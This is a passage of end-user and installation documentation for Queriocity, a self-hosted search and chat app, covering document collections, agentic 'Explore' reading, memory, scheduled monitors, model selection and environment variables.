- An optional **lock** — see [Locked spaces](#locked-spaces): chats in a locked space get no web
  search, URL fetching or image generation, for analysing something that must not leave the machine

### Collections

A **collection** is the other kind of grouping: it holds resources and nothing else — no chats, no
memory, no monitors. It can be marked [confidential](#confidential-collections-and-resources). It exists for reference material that belongs to no conversation, where
filing it into a space would mean inventing a project that does not exist.

Both kinds live under **Workspaces** in the sidebar, in two labelled sections — the entry is named for
what it lists, and "space" keeps its usual meaning everywhere else in the app: the kind that holds
chats. Each space's row counts its chats, memories and resources; a collection's, its resources. A
resource is tagged to a collection exactly as it is tagged to a space, from either panel, and
collections appear alongside spaces as [filter chips](#finding-things-in-a-large-library) in the
Resources list.

**Using a collection in a chat.** Pick one or more below the message box and that turn also reads
from their resources, whether or not the chat is in a space, in the way chosen under **Read** (below).
The selection is not stored on the chat: it is as cheap to change as the research mode beside it, and
stays until you unpick it or leave the chat — starting a new chat or opening another one clears it,
along with the Read choice, as it does a model pick. (Carried over, a confidential collection would
lock the next chat without asking.) Collection sources are cited `[C1]`, `[C2]` — distinct from the
`[F1]` labels a space's own tagged resources carry, so a citation is never ambiguous about which shelf
it came from.

In *Excerpts* mode, because these excerpts are asked for explicitly, they are not made to compete with whatever the space
itself holds: they carry their own retrieval budget rather than being ranked against it. A request
with collections selected therefore builds a somewhat larger prompt.

**How the collections are read.** Once a collection is picked, a **Read** choice appears below the
chips: **Auto** (the default), **Excerpts**, **Whole collection** or **Explore**. The chosen one's
description is shown under it.

- **Excerpts**: the passages nearest the question, as described above. Quick; suits a question
  *answered somewhere* in the collection.
- **Whole collection**: every document, for tasks *about* the collection: compare these papers, place
  my work among them, review my attached draft against these reviewed papers. See below.
- **Explore**: an agent for targeted questions across the documents ("which of these use GSN?",
  "does anything here contradict my section 3?"). See [Exploring a collection](#exploring-a-collection).
- **Auto** asks the small model, in one short call, which of the three fits the message, and falls
  back to Excerpts if it cannot say. The footer says what it chose and why ("Auto read the collection
  as Explore: a targeted question"), so you can override it next time.

The pick, like the collections, lasts for the chat. *Analyze in chat* on a collection's page and the
**Collection report** template set Whole collection.

**Accuracy, speed and AI usage** (timings from a local 26B model on an integrated GPU, and a fast cloud model):

| Mode | Reads | Good at | Can miss | Time and AI usage |
|---|---|---|---|---|
| **Excerpts** | the ~15 passages nearest the question | a fact or passage found in a few places | anything not near the question's wording; cannot cover a whole collection | fastest: one search, one normal answer |
| **Whole collection, in full** (small collections) | every document, side by side | links between documents, comparisons, style | detail in the middle of a very long prompt | one long call; on a local GPU about 5–6 min for 4 papers (~40k tokens) before the first word; on a cloud model the whole collection is paid for on every message |
| **Whole collection, per document** (larger ones) | every document, each read for the task | covering every document; nothing crowded out | cross-document detail the task did not ask for | one short call per document plus the answer; much faster than a long prompt on a local GPU; slightly more tokens than in full; cached per task |
| **Explore** | what the agent searches for and reads | targeted questions: which documents do X, checking specific claims | what the agent judges irrelevant | 5–20 short model calls; small prompts; quality depends on the model's tool use |
| **Auto** | — | — | a misjudged choice (it says which it made) | adds one quick small-model call |

**Working on the whole collection.** That turn reads every document, not the passages nearest the
question:

- **A small collection goes in full**: up to *Whole collection: full text up to* in Admin → Settings,
  set separately for local models (default 30,000 tokens) and cloud models (default: whatever fits the
  model's context). Seeing every document side by side finds the links between them best; a cloud model
  reads a long prompt quickly, while a local GPU slows sharply with prompt length.
- **A larger one is read document by document for your message.** Each document gets its own call,
  with your message as the task and the other documents' titles, and returns what it is; its authors,
  venue, year and funding; which of the other documents it cites or builds on; and the points in it
  that bear on the task (with short quotes) — or that it has nothing on it. The answer is then written from what every document
  said, so none is skipped and none is crowded out. Many short calls are also much faster than one long
  prompt on a local GPU, where reading slows sharply as a prompt grows.
- **An attached draft** (review it against the collection) is first summarised into a short card,
  which goes into every document's call so each is read with your draft in mind. The answer still gets
  the draft in full.
- **Each message is its own task.** Extracts are cached per document, model and task, so retrying
  is free, but a new question reads the documents again. For a quick follow-up on the answer, switch
  to *Excerpts* and chat normally.
- A document too long for one call is read in consecutive parts. If a call fails, the document's
  generic **digest** stands in. Digests are listed on the resource's page under *Digests*.
- Calls run one at a time on a local model and three at a time on a cloud model, where they count
  toward its cost and budget like any other call.
- The progress log shows each stage: *Reading documents (k of N)* for the per-document pass, then
  *Reading N documents in full (~T tokens)* or *Reading what the N documents said* while the model takes
  in its prompt before the first word, then *Writing answer*.
- The footer says how the collection was read: "12 documents read for this question, 3 with nothing on
  it", and whether what they said had to be shortened to fit.
- Each document is cited as `[C1]`, `[C2]`, one label per document.
- The turn makes no web search, and its answer is not cached, because the collection can change.

The built-in **Collection report** template asks for a summary of each work, how they relate, where they
agree and disagree, the pros and cons of each, and a comparison table. Choosing it sets *Whole
collection*. Save a good answer as a note with the answer's note action.

#### Exploring a collection

**Explore** answers a targeted question by working through the documents the way a person would,
rather than reading all of them. An agent (the answering model) has four tools:

- **list the documents**: label, title, one-line summary, and how many parts each has;
- **outline** a document: one line per part, saying what it covers and its headings;
- **search** the documents, or one of them: which document and part a passage is in, with an
  excerpt. Across all documents it returns each document's best matches first (up to 2 each, 8–30
  in all as the collection grows), so a paper full of matches cannot hide one with a few. A document
  whose best matches are clearly unrelated can be ruled out from that; one that did not appear, or
  whose matches are ambiguous, the agent searches or outlines on its own;
- **read** a part in full, and **note** a finding with where it is and a short quote.

A *part* is three consecutive indexed excerpts (about 5,000 characters), the same excerpts search
uses, so nothing is stored twice and a search hit names its part exactly. Outlines are written once by
the small model and cached until the document is re-indexed.

Before the agent's first step, the server itself shows it each document's passages nearest the
question (a *first look*), so every document is considered whatever the model then decides. With a
reranker configured, passages are held to a relevance floor of its own (Admin → Settings, *Explore:
minimum relevance*, default 0.05), separate from the retrieval floor *rag_min_relevance*. It is low on
purpose: question-to-passage scores run far lower than the scores retrieval floors are tuned on, and
the bare word "contract" scored 0.05–0.28 on the passages that discuss contracts. A document with
nothing above it is shown as having *nothing close*, and the agent is told it can rule it out without
searching it. If no document clears the floor, the first look says the message matched nothing as
worded and rules nothing out: a conversational message ("can you check again?") scores near zero
against everything. The agent's own searches show it every
hit it asked for, and it judges them itself; only hits above the floor are passed to the answer
unasked, while anything the agent finds relevant it notes. Without a reranker there is no floor, as
elsewhere in the app.

The agent keeps its prompt small, however long it explores: parts read earlier are dropped once read,
and its notes are restated at every step. After each part it reads it is asked for a note (offered, not
forced: a model that answers instead just ends the exploration), and to summarise a document it is told
to read the two or three parts that match most, not just one. The answer is written in a separate call
from the notes, the passages searches showed (up to about 15,000 characters), and **every part read**,
in full, most relevant first and above the floor (up to about 20,000 characters, or a quarter of the
model's room). A part is scored by its best stretch against the message *and* the agent's latest
searches, so a follow-up such as "check again" still ranks the parts read for "contract"; if no part
clears the floor, all are passed on, ranked — notes included or not, since a model's note may be a sentence where the part holds a
page. It also gets a list of where relevant material was found (which documents and parts) and must
account for each document on it, so it cannot call a document silent whose passages it was given. It is
asked to use everything relevant and be thorough; it cites `[C1]`. Reading the same part twice is
turned away. The progress log shows each search, read and note; the server log shows each step's tool
calls and the first look's score per document.

It stops when it judges its notes enough, or at a step limit (Admin → Settings, *Explore: step limit*,
default 20). If it hits the limit or its tool calls fail, it answers from what it noted so far, and the
footer says so. Like whole-collection mode, its answers are not cached, it follows the chat's model
pick, and confidential documents are read only in locked chats.

**Web search is opt-in.** By default Explore reads only the documents. Ticking *Also search the web*,
a checkbox beside the Explore chip (offered while Explore is chosen, never in a locked chat), gives the agent a
`web_search` tool for context the documents lack — a work they cite, whether something has changed
since. It is told to explore the documents first. Its results reach the answer as numbered web
sources (`[1]`, `[2]`… beside the documents' `[C1]`), with the instruction never to present them as
what a document says. Each query is screened by the same egress guard as the researcher's: the agent
has read the documents, so a query could carry their text out; an uncertain one is put to you, a
clear one refused. The search budget is that of a balanced question. Like the collection picks, the
choice resets on a new chat. A model that
handles many tool calls reliably works best; on a small local model, prefer *Whole collection*.

**Saving notes is opt-in too.** Ticking *Save notes* beside the Explore chip gives the agent a
`save_note` tool: it keeps findings as notes in your library, one concept per note — explained so the
note is useful without the documents, then how the documents use it — and every note must
cite the documents it draws on (`[C1]`, listed under *Sources* with the documents' titles). A note it
saves is marked as written by the model, unreviewed, and a draft. It may rework its own unreviewed
drafts, keeping the old text as an [earlier version](#notes), but never a note you wrote or reviewed: a
note of that title is left alone and the draft is saved beside it as *Title (draft)*, linking to it. In a
locked chat the notes are confidential. With web search on too, the agent may look up a concept it
cannot explain confidently; a web result it cites is listed under *Sources* beside the documents, and
a note must still cite a document. The step limit doubles while saving notes, and grows with the collection to a step per part plus room to save (up to 100); the first look is skipped, since every document is covered whatever the wording. If exploring stops
with a document unread, the agent is told once which, and may go on. The answer reports the notes
saved — one line each, and which documents no note cites — rather than writing them out again. If exploring ends with nothing saved — the model answered instead of calling a tool — or at the
step limit, one more pass, offered only `save_note`, saves the findings from what was read and noted,
besides the notes already saved; if still nothing is saved, the answer says so rather than claiming otherwise. **Compile into notes**, on a collection's page (or a space's), opens a new chat set up
for this — Explore with *Save notes* on, web search off, and a prompt to go through every document and save its
main concepts — for you to check and send. **Save notes from this document**, on a document's page, does the same for that one
document, read with no collection picked — fewer documents to share the steps. The page then lists
the notes saved from it (any agent note citing it, from either action), so it is not redone by
mistake: running it again asks first, and deleting those notes clears the list.

*Summarize resources* is offered in spaces only: it saves a memory, which only a space's chats read.
In a collection, use *Analyze in chat*, whose per-document reading is cached and reused.

**In a space.** A space's tagged resources are read the same ways, so promoting a collection to a
space loses nothing. In a space chat the selector, labelled *Read this space's resources*, appears
with nothing picked. *Excerpts* is the default there and is the space's usual per-turn search;
*Auto* is offered only once a collection is picked, since choosing per message would cost a
small-model call on every message in the space. *Whole collection* and *Explore* read the space's
resources and any picked collections as one set, labelled `[C1]`… throughout, in place of the
space's search for that turn — the same passages are not given twice under `[F]` and `[C]` labels.
Both still get the space's memory (without its resource excerpts), and a space chat follows the
space's lock as always. With nothing to read (a space with no resources), they fall back to
excerpts. The space's page offers *Analyze in chat* too: a new chat in the space set to *Whole
collection*.

**Promotion.** A collection can be turned into a space from its detail view, keeping every tagged
resource — nothing moves, because both kinds tag the same way. This is one-way: a space that already
holds chats, memories and possibly a lock has no sensible reading as a collection, so the reverse is
refused.

**A confidential collection** (eye icon on its row) keeps its documents to locked chats; see
[Confidential collections and resources](#confidential-collections-and-resources).

### Assigning chats to spaces

Chats can be assigned or reassigned to spaces from the chat header or space detail view. When a chat is first assigned to a space, memories are retroactively extracted and the chat history is indexed for RAG. Auto-extracted memories follow the chat if it is moved or removed.

A chat in a **locked** space can only be moved to another locked space, and deleting a locked space
deletes its chats rather than releasing them — otherwise either action would quietly hand web access
back to a conversation that was analysed without it.

### RAG (retrieval-augmented generation)

When a space has a RAG budget configured (Admin > System settings), each request performs semantic retrieval on top of the fixed memory block:

- **Chat history RAG** — past messages in the space are chunked and embedded. The chunks most relevant to the current query are injected as `## Relevant past conversations` in the system prompt, surfacing details that weren't captured by memory extraction. In a space the model also has a `search_space_history` tool, so it can go looking for older discussion itself when the automatically injected excerpts don't cover what you're asking about ("what did we decide about X last month?"). Results carry the chat title and date, and the current conversation is excluded since it is already in context.
- **Tagged file RAG** — if library files are tagged to the space (see below), relevant excerpts are injected as `## Relevant document excerpts`. The model can also call the `uploads_search` tool on demand for the full personal library.

Space RAG can be toggled per user in **Settings** (see [Settings](#settings)).

#### Chat index

For RAG over chat history to work, messages must be indexed. New messages are indexed automatically after each response. When a chat is first assigned to a space its history is indexed retroactively. The space sidebar shows **Chat index: N/M sessions** — click **Rebuild index** to (re-)index all chats at any time.

### Tagged resources

Any file in your library can be tagged to a space from the space detail view, or from the resource's own detail panel in [Resources](#resources) — the same tagging serves [collections](#collections). Tagged resources are searched semantically on every request in that space (within the RAG budget), injecting relevant excerpts as additional context. This is useful for persistent reference material — specs, style guides, background documents — that should inform all conversations in the space.

#### Fine-grained context control

Each tagged resource and each space memory has a **checkbox** in the space detail panel. A resource's
name opens its page in Resources.

- **Tagged resources** — checking one or more restricts the next query to those documents; unchecked resources are excluded. When nothing is checked, all tagged resources are searched as usual. This holds for every way of [reading the space's resources](#collections): *Whole collection* and *Explore* read only the checked ones too. A collection's page has no checkboxes, since a collection has no chats.
- **Space memories** — checking one *guarantees* it a place in the next query's context. The rest of the memory budget is still filled with whatever else is most relevant, so pinning adds to the selection rather than replacing it.

This lets you focus a query on a specific document or make sure a particular note is present, without removing anything from the space permanently.

#### Summarize resources

The tagged resources section has a **Summarize resources** button. Clicking it sends all tagged resource content through the chat model and saves the result as a new space memory (type: *extraction*). This is useful for distilling a set of documents into a standing summary that the model can draw on in every conversation.

To do the same to one resource, and keep the result as an editable note rather than a memory, use [Transform](#resource-detail-and-transforms) in that resource's detail view.

### How memory works

- After each assistant response, the small model extracts noteworthy facts, preferences, and decisions and saves them to the space.
- **New facts are reconciled against existing ones on write.** Rather than appending everything, the small model decides whether each fact is genuinely new, supersedes an existing memory, or is already covered — so "I've moved to SQLite" replaces "I use Postgres" instead of sitting next to it. A memory you wrote yourself, or marked *always keep*, is never overwritten or discarded this way.
- **Memories are selected by relevance to the question**, not by age. Each memory is embedded, and the ones nearest the current query (re-scored by the reranker when one is configured) are injected up to the token budget. A space can therefore hold far more memories than fit in one request without the older ones becoming unreachable. Without a configured embedder, or on a request with no query text, selection falls back to newest-first.
- You can view, add, edit, and delete individual memories in the space detail view.
- **★ Always keep** — starring a memory (the star appears on hover, and is always visible on a touch screen) injects it in every request regardless of relevance, and protects it from being merged away by compaction. Use it for standing instructions and facts that must never be dropped.

### Memory compaction and management

The memory panel header exposes several actions:

- **Compact** — feeds all memories to the small model, which merges near-duplicates and removes redundant entries. No-ops if already within the target token budget. Always-keep memories are left untouched.
- **Recreate all** — clears all auto-extracted memories and re-runs extraction across all chats. Manual and always-keep memories are preserved. Shows live `Processing (x/y)` progress.
- **Clear all** — deletes all memories in the space (with confirmation).
- **Dream** — optional nightly scheduled pass. Configured by an administrator in Admin > System settings (hour, threshold, target). This mode either compacts any space whose memories exceed the size threshold, or (in deep dream mode) recreates memories from chats using a more capable thinking model for increased memory quality. Manual and always-keep memories survive both passes.

Individual chats in a space also have a **Recreate memories** action that re-extracts memories for that chat only.

### Memory about you

Space memory is scoped to one space. Some things are true everywhere — the language you work in, how you want answers written, lasting constraints — and repeating them in every space is tedious. **Settings > About you** keeps a short list of such facts and injects them into *every* chat, including chats with no space at all.

It is **off by default**, and deliberately narrower than space memory:

- **Nothing is written automatically.** Facts arrive only when you type one, when the assistant calls its `save_user_fact` tool, or when you accept a suggestion. Space memory can afford automatic extraction because a wrong fact is wrong in one space; a wrong fact here would colour every future conversation.
- **Suggest from my chats** reads your most recent chats and proposes durable facts about you, which you accept or dismiss one at a time. Nothing is stored until you accept it. The scan reads only your own chats, and skips monitor runs — a recurring monitor prompt describes a scheduled task, not you. Choose the depth (20 / 50 / 100 / 200 chats) next to the button: it is one small-model call per chat, so a deeper scan takes proportionally longer. Progress is streamed as it goes.
- **Expect few suggestions, and expect them to be about you.** Most conversations contain nothing that belongs in a permanent profile, so a scan of 100 chats commonly yields a handful of entries. Facts about a conversation's *subject* — a product's specifications, who runs which company, what you asked about once — are rejected: they are true but say nothing about how you want to be helped, and they would be injected into every future prompt. Each chat may contribute at most two suggestions and they are taken in rotation, so one long conversation cannot fill the list, and rewordings of the same trait are collapsed.
- Contact details, phone numbers and anything resembling a key are never suggested, and the assistant's `save_user_fact` tool refuses to store them — a profile injected into every prompt is the wrong place for an identifier. Facts you type yourself are not filtered.
- Entries are relevance-ranked and starrable exactly like space memories, against a separate, smaller token budget (Admin > System settings, default 300).
- Where a user memory and a space memory disagree, the prompt tells the model to prefer the space — the more specific context wins.
- When the setting is off, neither the block nor the `save_user_fact` tool is added, so prompt size and tool count are unchanged.

---

## Monitors

**Monitors** are scheduled queries that run automatically on a recurring interval and store their results as chat sessions. Manage them in the **Monitors** tab of the **Chats** view (a monitor is a recurring chat, so it lives with the chats).

Each monitor has:

- A **prompt** — the query sent to the model on each run
- A **research mode** — Balanced or Thorough. Flash is not offered: it never searches, so a fixed prompt would get much the same answer every run
- A **schedule** — how often to run (e.g. every 6 hours, daily, weekly)
- An optional **run time** — for daily/weekly monitors, the hour of day to run (e.g. 02:00)
- A **keep count** — rolling window; older runs are pruned automatically once the limit is reached (default 3)
- An optional **space** — associates the run with a space so its context and memories are available

### Creating a monitor

Click **New monitor** under Chats → Monitors. The editor has two tabs:

**General** — fill in the prompt, pick a mode and interval, and save. The first run fires after one full interval — use **Run now** (▶) to get an immediate result. It runs in the background, so you can leave the page meanwhile.

**News sources** — optionally select RSS feeds from a curated catalog of global news outlets. Sources are grouped by region (Americas, Europe, Asia, Africa, Middle East, Oceania) and topic (Technology, Finance, Science & Nature, Culture & Arts, Sports). Each source shows its name, topic, type, and ownership. Use the **all / none** shortcuts to select entire groups at once.

**Model** — a monitor runs on the default chat model unless you choose another one you may pick in chats. A cloud model costs money on every run, from your monthly budget; when that is spent, or the model is no longer available, the default model answers and the answer says why. A global monitor runs for every subscriber, so an admin can only give it a local-network model. Monitors never use the thinking model.

When news sources are selected:
- Feeds are fetched at run time and injected as context, bypassing web search
- Each article carries metadata (source name, topic, type, ownership, region) which the model can reference in its output
- The prompt textarea shows a suggested starter prompt; click **↑ Use suggested prompt** to pre-fill it
- The total volume of feed content is bounded by the **RSS feeds** limit (Admin > System settings > Context use), a share of what the monitor's model can read; items per feed and content length per item scale automatically to stay within that budget
- Articles older than 3 days are skipped, or older than the monitor's interval plus a day when that is longer. Feeds that give no dates are used as they are; a feed whose articles are all too old is named in the server log
- If the articles still exceed what fits in the model's context window, each feed's oldest are left out first

The news feed catalog is defined in `docker/data/global_news_rss_feeds.json`. Edit that file and rebuild the Docker image to add, remove, or update sources.

### Run history

Each monitor card shows the last run time and next scheduled run. Click the **›** chevron to expand the run history. Each run is a link that opens the full chat session — you can ask follow-up questions, download the response, or use it like any other chat. Once the keep count is exceeded, the oldest run is deleted permanently.

If you add follow-up messages to a monitor run, that session is kept permanently and graduates to a regular chat — it will no longer be pruned.

### Schedule

Interval quick-picks (1 hour, 6 hours, daily, weekly) are available, as well as a free-form picker (any number of hours or days, minimum 1 hour). For daily and weekly intervals you can additionally pick a **Run at** hour so the monitor fires at a predictable time of day rather than inheriting the creation time.

The run hour is interpreted in your configured timezone (set in **Settings → Timezone**). If no timezone is configured, server time is used (UTC in Docker).

The schedule can be changed at any time — the next run is rescheduled from the moment of the edit.

### Global monitors

Admins can create **global monitors** visible to all users. Users subscribe to them from the "Browse global monitors" section at the bottom of the Monitors tab. Each subscriber receives their own independent copy of every run — results are not shared between users. Global monitors are created and managed in the **Monitors** tab (admin section at the bottom) or in the **Admin panel**.

---

# Installation guide

## Requirements

| Dependency                           | Purpose                     |
| --------------------------------------| -----------------------------|
| [Bun](https://bun.sh) ≥ 1.1          | Runtime & package manager   |
| [SearXNG](https://docs.searxng.org/) | Private meta-search backend |
| Ollama or any OpenAI-compatible API  | Language model serving      |

## Installation

```bash
git clone https://github.com/fwarg/queriocity.git
cd queriocity
bun install
```

### Database

No migration step is needed. The schema is created and upgraded automatically at startup by
idempotent DDL in `src/server/lib/db.ts`, so the database file appears on first run and
existing installs pick up new columns when you restart.

### Choosing a model per message

Admins can offer extra models that users pick from a menu next to the research modes; a pick lasts for the chat it was made in and goes back to the default when another chat is opened or a new one started. There are two kinds of provider, both managed under **Admin → Models**:

- **Cloud** — OpenAI-compatible services (presets for OpenRouter and Cortecs), metered against budgets. A provider has a currency and an optional monthly cap; each model has prices per million tokens. Both presets report their own cost in each response (OpenRouter in credits = USD, Cortecs in millionths of a euro); with **Cost reported by the provider** set, that figure is what is charged to budgets, and the catalogue prices are only a fallback for calls that report none. A routing service's hosting provider (Cortecs' `x-cortecs-provider` header, OpenRouter's `provider` field) is stored with the answer and shown as "Cloud · Cortecs via entrim". Cortecs was seen ignoring `max_tokens` (a 5-token request returned 73), so set an output limit in its console as well; the catalogue's output cap may not bind there. HTTPS only (HTTP to `localhost` allowed). API keys stay in env: a provider names its key's env var, which must end in `_API_KEY` (e.g. `OPENROUTER_API_KEY=...`). A cloud model is sent the whole prompt, including memory and document excerpts, so a cloud message is not private: users confirm this once before their first cloud message (stored in their settings and enforced by the server), a warning stays under the input while a cloud model is picked, and the answer's footer names the provider it went to. Every answer is stored with the model that wrote it: a reopened chat shows a badge ("Default (Gemma4-26B)", a local model's name, or "Cloud · Provider" for a cloud model), and a Markdown export notes the model beside each answer.
- **Local network** — a bigger model on your own hardware that you do not want as the default. Plain HTTP is fine and a key is optional; it is not metered and carries none of the cloud warnings, so its address must be on this machine or LAN (an IP address, or a `.lan`/`.local`/`.internal` name) or the catalogue is refused. It is the only kind a locked space may use, and only when its address is on this machine or LAN.

**Adding models.** Save a provider, then **Browse models** under it: a searchable list with context size and price as the provider states them. **Add** fills in an entry; context is started at 256,000 tokens and output at 8,000 at most, since filling a larger window is slow and costly, and both can be raised. OpenRouter and Cortecs state everything; a local server usually gives only names (LiteLLM also gives limits if its config has them), so check the context size there. While the list is loaded, an entry whose price or limits no longer match says so and offers **Apply**. **Add manually** works for anything not listed.

**Default models.** The top of **Admin → Models** sets the default chat, thinking and small (background helper) model without a restart. Env is used for any role left alone, and again if a chosen model becomes unusable. Only enabled local-network models can be chosen, because the defaults also answer in locked chats; such a model cannot be disabled or removed until another default is set. Embeddings stay in env: changing them rebuilds every stored vector.

Each model has a role — chat, thinking or both — a context size and an output cap. A chat model also answers flash; a thinking model is offered in thorough only, where it runs the research with thinking switched on and the default model writes the answer. **Test** sends one tiny request with the saved settings (metered, for a cloud model). A provider can carry extra request fields sent with every call, e.g. Cortecs `{"preference": "cost", "eu_native": true, "allow_zero_data_retention": true}`, and a model can add its own on top (the model's win), e.g. pinning Cortecs to one hosting provider with `{"allowed_providers": ["…"], "provider_order": "custom"}` so the price entered for that model matches what is billed. Values may be text, numbers, true/false or lists of text; fields that would change the model, messages, tools or output limits are refused.

In **Admin → Users**, each user's **Models ▾** fold-out switches model picking on for them, with access per provider: a monthly budget for a cloud provider (blank = no access), a tick for a local one, and their spend this month. **Admin → Models** shows each cloud provider's spend against its cap; months are UTC. A cloud model's reasoning, which providers send in a separate field, is shown under *show thinking* like a local model's. If a cloud model fails, the note under the answer gives the provider's error message. The note under an answer names just the model; the badge on the answer says where a cloud answer went (amber, e.g. *Cloud · Cortecs via entrim*), and its tooltip adds the cost and the tokens the answer used — input, output (with reasoning, where the provider reports it) and the number of model calls, counted for local models too. Helper calls on the small model (titles, Auto's choice, outlines) are not included; a cached answer made no calls and shows none. The context meter is sized for whichever model the next message will use: each catalogue model has its own **Context tokens**, default models from env theirs from `CONTEXT_TOKEN_LIMIT`. A call stopped before the provider reports its usage is still charged, as an estimate from the prompt and the text received. A pick falls back to the default model, with a note under the answer, when it does not apply (image mode, a locked space, a thinking model outside thorough), when the model or provider is disabled or its key unset, when the user has no access, or when a budget or cap is spent. Image mode and background helpers (titles, query rewriting, memory) always use the default models; a monitor uses its own model if it has one.

## Environment variables

Create a `.env` file (or set variables in your shell): An empty value (`NAME=`) counts as unset and gets the default; a number that does not parse also gets the default. Except where noted, a change takes effect on restart.

```dotenv
# ── Unified base URL (optional shorthand) ────────────────────────────────────
# If all your models are served from the same endpoint (e.g. LiteLLM, Ollama),
# set BASE_URL and BASE_PROVIDER once. Every service falls back to these unless
# overridden by its own *_BASE_URL / *_PROVIDER vars.
BASE_URL=http://host.docker.internal:8000/v1     # Set your url/port, e.g. localhost, host.docker.internal (if using docker on Linux, etc)
BASE_PROVIDER=openai                             # "openai" or "ollama"; default: openai
# Note on "ollama": Queriocity talks to Ollama through its OpenAI-compatible API at /v1
# rather than the native /api. A base URL ending in /api (or with no path) is rewritten to
# /v1 automatically with a startup warning, so existing setups keep working — but update the
# value to end in /v1 to silence it.

# ── LLM: chat model ──────────────────────────────────────────────────────────
# Base chat model
# CHAT_PROVIDER=ollama                        # falls back to BASE_PROVIDER
# CHAT_BASE_URL=http://localhost:11434/v1     # falls back to BASE_URL (Ollama: use /v1, not /api)
# CHAT_API_KEY=sk-placeholder
CHAT_MODEL=qwen3.5-instruct                      # Model name/alias from your LLM endpoint
# CHAT_MODEL_LABEL=Qwen 3.5                      # Optional display name in the model menu ("Default (Qwen 3.5)"); the model name if unset
# FLASH_MODEL=small                              # Optional. Set to "small" to use SMALL_MODEL for flash mode instead of CHAT_MODEL

# ── LLM: thinking/reasoning model (researcher phase) ─────────────────────────
# Optional. When set, used for the researcher phase in thorough mode when the
# "Use thinking model" setting is enabled in the UI. Falls back to CHAT_* if unset.
# THINKING_PROVIDER=openai
# THINKING_BASE_URL=
# THINKING_API_KEY=
THINKING_MODEL=qwen3.5-thinking
# THINKING_MODEL_LABEL=Qwen 3.5 thinking        # falls back to the model name, or to CHAT_MODEL_LABEL when THINKING_MODEL is unset

# ── LLM: small model (query reformulation) ───────────────────────────────────
# Optional. Use a fast 1–3 B model for best latency. Falls back to CHAT_* if unset.
# SMALL_PROVIDER=ollama
# SMALL_BASE_URL=http://localhost:11434/v1
# SMALL_API_KEY=                            # falls back to CHAT_API_KEY
SMALL_MODEL=qwen3.5-small
# SMALL_MODEL_LABEL=Qwen 3.5 small              # shown when flash runs on it (FLASH_MODEL=small)

# ── LLM: embedding model ─────────────────────────────────────────────────────
# EMBED_PROVIDER=ollama
# EMBED_BASE_URL=http://localhost:11434/v1    # falls back to CHAT_BASE_URL
# EMBED_API_KEY=                              # falls back to CHAT_API_KEY
EMBED_MODEL=nomic-embed-text
EMBED_DIMENSIONS=1536                       # must match the model's output size
# EMBED_CONTEXT_TOKENS=1024                 # CAPACITY: your embedding server's context. Decides how
#                                            # many chunks fit in one request; more = fewer round
#                                            # trips during indexing, nothing else. 2048-4096 is
#                                            # plenty — do not run it at 32k for this workload.
# EMBED_MAX_INPUT_CHARS=2500                 # QUALITY: most of one string that becomes one vector.
#                                            # ~600 tokens. Long passages average into vectors that
#                                            # match everything weakly, so this stays small on
#                                            # purpose; it bounds *queries*, which are never chunked.
#                                            # Clamped to fit one request.
# EMBED_QUERY_PREFIX="query: "               # for asymmetric models: what marks a search, a stored
# EMBED_DOCUMENT_PREFIX="passage: "          # text, and a like-with-like comparison. Quoted, so the
# EMBED_SIMILARITY_PREFIX=                   # trailing space survives. See configuration.md.

# ── Reranker (optional) ───────────────────────────────────────────────────────
# When RERANK_MODEL is set, a cross-encoder reranker reorders accumulated sources
# by relevance before the thorough-mode writer pass, reorders library search
# results, and judges "Similar content" candidates. RERANK_BASE_URL defaults to
# BASE_URL if unset. Scores are used as 0–1 relevance: a server returning raw
# logits (llama.cpp's /rerank) is detected and passed through a sigmoid, so the
# relevance floors in Admin → Settings mean the same on any reranker.
# RERANK_BASE_URL=http://localhost:8097
RERANK_MODEL=qwen3-reranker
# RERANK_TIMEOUT_MS=30000                     # reranking is an optimisation and falls back to the
#                                              # original order, so it gives up quickly

# ── Image generation (optional) ──────────────────────────────────────────────
# When set, enables the Image mode for generating and editing images.
# Point to any OpenAI-compatible diffusion server (ComfyUI, A1111, etc.).
# IMAGE_BASE_URL=http://localhost:8188   # base URL of diffusion server
# IMAGE_API=sdapi                        # request dialect: "openai" (default, portable but cannot
#                                        # express steps or seed) or "sdapi" (A1111 shape, where both
#                                        # work). See Quality hints below
# IMAGE_CFG_SCALE=                       # guidance/CFG scale, sdapi only; unset keeps the server default
# IMAGE_MODEL=                           # optional model name/alias sent to the server. Also recorded
#                                        # in each generated image's provenance metadata — left unset,
#                                        # the server picks its own default and the metadata names no
#                                        # model, since the app cannot know what was chosen
# IMAGE_STEPS_DRAFT=8                    # inference steps behind the draft/balanced/high quality
# IMAGE_STEPS_BALANCED=16               # hints. Model-dependent: a distilled model (schnell, turbo,
# IMAGE_STEPS_HIGH=24                    # LCM) needs a handful, an SD1.5-era one 25+. Defaults suit
#                                        # a guidance-distilled FLUX-class model
# IMAGE_TIMEOUT_MS=300000                # generation/edit timeout (default 5 min); catches a stuck
#                                        # diffusion server without cutting off slow renders
# IMAGE_STORAGE_DIR=/images              # where generated images are written (default: /tmp/queriocity/images).
#                                        # In Docker this MUST point at a mounted volume — the default lives
#                                        # inside the container and every image is lost on the next restart.
#                                        # docker/compose.yml already sets it to /images and mounts ./data/images.

# ── SearXNG ───────────────────────────────────────────────────────────────────
SEARXNG_URL=http://localhost:4000  # url to your searxng instance
# SEARXNG_ENGINES=                            # comma-separated engine list; blank = SearXNG defaults
# SEARCH_DEFAULT_CATEGORIES=general,news      # categories queried when the user picks none in the UI.
#                                              # SearXNG otherwise defaults to `general` alone, so engines
#                                              # enabled under another category are never queried at all —
#                                              # check what yours are registered under before setting this.
# Keyed search-API fallback (optional). Tops up a weak SearXNG result (e.g. engines suspended
# on a blocked exit IP) on either of two conditions — fewer than SEARCH_API_MIN_RESULTS results,
# or no engine from SEARCH_MAJOR_ENGINES contributed — and is capped per request/monitor-run, so
# the free SearXNG path stays primary and cost stays bounded. Unset = disabled (default).
# SEARCH_API_PROVIDER=mojeek                  # currently only: mojeek (get a key at mojeek.com)
# SEARCH_API_KEY=                             # provider API key
# SEARCH_API_MAX_PER_REQUEST=3                # max paid fallback calls per request/run (0 disables)
# SEARCH_API_MIN_RESULTS=3                    # top up via the API when SearXNG returns fewer than N results (1 = empty-only)
# List YOUR broad, general-purpose engines to enable a second top-up rule: the API is also called
# when none of them contributed, however many results came back — a full page from a niche index
# alone looks healthy but answers nothing. Empty (the default) leaves the rule off; the code
# assumes no engine names. Names match their parent, so "brave" also covers "brave.news".
# ⚠ With your main engines blocked this fires on nearly every search, so raise
# SEARCH_API_MAX_PER_REQUEST too — otherwise the budget is gone before the agentic steps run.
